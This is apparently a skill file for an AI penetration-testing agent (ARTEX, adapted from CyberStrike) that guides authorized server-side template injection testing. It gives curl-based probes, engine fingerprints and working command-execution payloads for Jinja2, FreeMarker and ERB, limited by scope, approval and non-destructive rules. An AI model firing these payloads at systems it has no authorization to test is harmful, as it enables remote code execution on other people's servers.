---
name: attack-ssti
description: "Invoke this skill for authorized Server-Side Template Injection testing: inject arithmetic/probe payloads into parameters, fingerprint the template engine, confirm evaluation or command execution safely, and bind baseline/proof traffic before reporting."
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-ssti`
> (`.cyberstrike/skill/attack-ssti/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`).
> Source: https://github.com/CyberStrikeus/CyberStrike (AGPL-3.0-only;
> Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; CyberStrike-only tester replaced with curl probes; ARTEX evidence, scope
> and non-destructive rules added. See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests through the task's
>   recording proxy/egress controls; respect the noise profile, impact budget and approval gates.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded traffic
>   (`traffic_refs` with `baseline` and `proof` roles) and verbatim `evidence_quotes`;
>   `prove_goal` fails closed without verified evidence.
> - Keep exploitation minimal and non-destructive: prove evaluation with a benign calculation or
>   a read-only command (e.g. `id`, `whoami`, `hostname`). Do not write files, open shells, alter
>   data, or pivot to other hosts. Use only test inputs/objects you own or are authorized to test.

# Server-Side Template Injection (SSTI) — ARTEX adaptation

## Objective

Determine whether user input is evaluated as a server-side template expression, identify the
engine, and prove the effect (expression evaluation, data exposure, or command execution) with
captured traffic.

## Phase 1: Locate candidate inputs

Look for parameters, headers, cookies, file names, or stored fields that are rendered into
responses, emails, PDFs, or error pages. Prioritize reflected text fields, search queries,
notification templates, and profile/display-name fields captured in `traffic_search`.

## Phase 2: Detection payloads

Start with harmless arithmetic probes; compare against a baseline with a plain string value.

```bash
# Baseline: plain text value (URL-encoded as needed)
curl -s "https://TARGET/search?q=hello-baseline" -o /tmp/ssti_base.txt

# Generic arithmetic probes (test one per request; keep payloads URL-encoded)
curl -s --data-urlencode "q={{7*7}}" -G "https://TARGET/search"
curl -s --data-urlencode "q=\${7*7}" -G "https://TARGET/search"
curl -s --data-urlencode "q=<%= 7*7 %>" -G "https://TARGET/search"
curl -s --data-urlencode "q=#{7*7}" -G "https://TARGET/search"
```

Expected engine indicators on an evaluated payload:
- `{{7*7}}` -> `49` (Jinja2, Twig, Nunjucks and others)
- `${7*7}` -> `49` (FreeMarker, Velocity, JSP EL, Thymeleaf variants)
- `<%= 7*7 %>` -> `49` (ERB, JSP)
- `{{7*'7'}}` -> `7777777` (Jinja2 string multiplication; Twig yields `49`)

For POST/JSON endpoints, inject the payload into the relevant field and resend the captured
request shape:

```bash
curl -s -X POST "https://TARGET/api/render" \
  -H "Content-Type: application/json" \
  -d '{"template":"{{7*7}}"}'
```

An evaluated arithmetic result is a strong lead; confirm the engine and impact before reporting.

## Phase 3: Engine fingerprinting (bounded, read-only)

Use probes that reveal engine identity without destructive effects:

```
{{config.items()}}                    # Jinja2 (Flask/Python) - config exposure if rendered
{{7*'7'}}                             # Jinja2 -> 7777777; Twig -> 49
${T(java.lang.Runtime)}               # Spring EL / Java expression languages
<#assign x=1>${x}                     # FreeMarker
{{_self.env.getFilter('id')}}         # Twig
<%= 7*7 %>                            # ERB (Ruby)
```

Some probes trigger errors rather than output; the error text can identify the engine. Record
the exact payload and response fragment using `traffic_get`.

## Phase 4: Controlled impact proof

Escalate only as far as needed to demonstrate the vulnerability. Prefer a read-only command
with unambiguous output:

```bash
# Jinja2 (Flask/Python) - run a benign command; adjust index only if needed
curl -s --data-urlencode "q={{config.__class__.__init__.__globals__['os'].popen('id').read()}}" -G "https://TARGET/search"

# FreeMarker (Java)
curl -s --data-urlencode 'q=${"freemarker.template.utility.Execute"?new()("id")}' -G "https://TARGET/search"

# ERB (Ruby)
curl -s --data-urlencode "q=<%= \`id\` %>" -G "https://TARGET/search"
```

For Twig/PHP, use the documented engine gadget only when the target is authorized to test that
impact; otherwise stop at engine evidence and record the remaining risk as a follow-up.

Keep commands read-only (`id`, `whoami`, `hostname`). Do not read `/etc/shadow`, environment
secrets beyond proving execution, or modify files. If command execution is proven, report it;
do not escalate to shells or persistence.

## Phase 5: POST / header / stored contexts

Test POST bodies, headers (`User-Agent`, `Referer`), and stored fields that later render in
another view. For stored SSTI, capture the write request and the later render response; both
belong in the evidence trail. Use a unique marker string to locate the rendered response with
`traffic_search` (`body_contains`).

## What constitutes a finding

| Finding | Severity | Proof |
|---------|----------|-------|
| Command execution achieved (benign command output) | Critical | Response shows command output; engine identified |
| File read via template engine | Critical | Only if scope permits; demonstrate with a harmless file (e.g. `/etc/hostname`) |
| Config/environment data exposed through template evaluation | High | Response contains sensitive config values |
| Server-side expression evaluation only (e.g. `7*7=49`) | Medium/High | Payload evaluated in response; no further impact shown yet |
| Client-side template injection only | Low (unless XSS impact) | Browser execution proof required |

## Evidence requirements (ARTEX)

1. **Baseline traffic**: benign input with the same request shape (captured in the proxy).
2. **Proof traffic**: the payload request and the response showing evaluated output, leaked
   config, or command output (captured in the proxy). Use `traffic_search`/`traffic_get` to find
   and inspect both.
3. Call `report_finding` with `vulnclass: "ssti"`, the reproduced impact and `traffic_refs`
   (`baseline` / `proof`). Attach exact `evidence_quotes` from the bound proof response via
   `update_finding_report`.
4. Call `record_coverage` with `risk_area: "ssti"`, surface, actor, outcome and evidence ID.

## Tools available in ARTEX

- `curl` through the recording proxy; Python stdlib / `jq` if needed to encode payloads.
- `traffic_search`, `traffic_get`, `traffic_blob`, `diff_identity`.
- `record_fact`, `record_coverage`, `report_finding`, `bind_finding_traffic`,
  `update_finding_report`, `dnslog` (operator callback host if needed).

## References

- [PortSwigger: Server-side template injection](https://portswigger.net/web-security/server-side-template-injection)
- [PayloadsAllTheThings: SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
- [OWASP WSTG: Testing for Server-side Template Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection)
